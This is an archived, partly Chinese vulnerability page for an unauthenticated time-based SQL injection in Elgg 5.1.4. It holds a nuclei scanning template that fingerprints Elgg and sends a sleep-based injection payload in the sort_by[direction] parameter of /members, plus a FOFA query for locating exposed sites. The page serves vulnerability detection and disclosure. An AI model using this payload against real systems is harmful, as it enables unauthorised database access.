---
title: 'elgg-sqli: Elgg 5.1.4 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: elgg
product: Elgg 5.1.4
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/elgg-sqli.yaml
biupoc_url: https://poc.biu.life/ti/ktHm7UMfyQxsNmEQwScRrrOCq786Qo09uhG5XOBp-OEEXOXhKRhm3duqjISlm9HuaMiRXUEw0hrmw0Q
references:
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.4
- https://github.com/projectdiscovery/nuclei-templates
- https://wiki.shikangsi.com/profile/440/?page=3
- https://github.com/zeroChen00/exp-poc
- https://github.com/projectdiscovery/nuclei-templates/releases
---

# elgg-sqli: Elgg 5.1.4 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ktHm7UMfyQxsNmEQwScRrrOCq786Qo09uhG5XOBp-OEEXOXhKRhm3duqjISlm9HuaMiRXUEw0hrmw0Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Elgg 5.1.4
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Elgg 5.1.4 version has a SQL Injection vulnerability in the sort_by[direction] parameter. This vulnerability allows an unauthenticated attacker to manipulate SQL queries by injecting malicious SQL code, potentially leading to unauthorized data access or database compromise. No user authentication is required to exploit this vulnerability.

## PoC

```yaml
id: elgg-sqli

info:
  name: Elgg 5.1.4 - SQL Injection
  author: s4e-io
  severity: high
  description: |
    Elgg 5.1.4 version has a SQL Injection vulnerability in the sort_by[direction] parameter. This vulnerability allows an unauthenticated attacker to manipulate SQL queries by injecting malicious SQL code, potentially leading to unauthorized data access or database compromise. No user authentication is required to exploit this vulnerability.
  reference:
    - https://github.com/4rdr/proofs/blob/main/info/Elgg_unauth_SQLi_5.1.4.md
    - https://github.com/Elgg/Elgg
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    vendor: elgg
    product: elgg
    fofa-query: icon_hash="413602919"
  tags: elgg,sqli,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains(body,"elgg.js")'
          - 'status_code == 200'
        condition: and
        internal: true

  - raw:
      - |
        @timeout: 20s
        GET /members?sort_by%5Bproperty%5D=name&sort_by%5Bproperty_type%5D=metadata&sort_by%5Bdirection%5D=desc%2c(select*from(select(sleep(6)))a) HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'duration >= 6'
          - 'contains(body,"All members")'
          - 'status_code == 200'
        condition: and
# digest: 4a0a00473045022065948f3deab09fa64cbe67976a8902b14a659eb2bd72f3cd671beae05b34b712022100ff27a52ee583a02ed3a17756182093e3507435935bd6529aa0f58e1b70158ed4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_elgg-sqli-elgg-5-1-4-sql-injection.yaml`](../../pocs/2025/2025_elgg-sqli-elgg-5-1-4-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/elgg-sqli.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.4
- https://github.com/projectdiscovery/nuclei-templates
- https://wiki.shikangsi.com/profile/440/?page=3
- https://github.com/zeroChen00/exp-poc
- https://github.com/projectdiscovery/nuclei-templates/releases
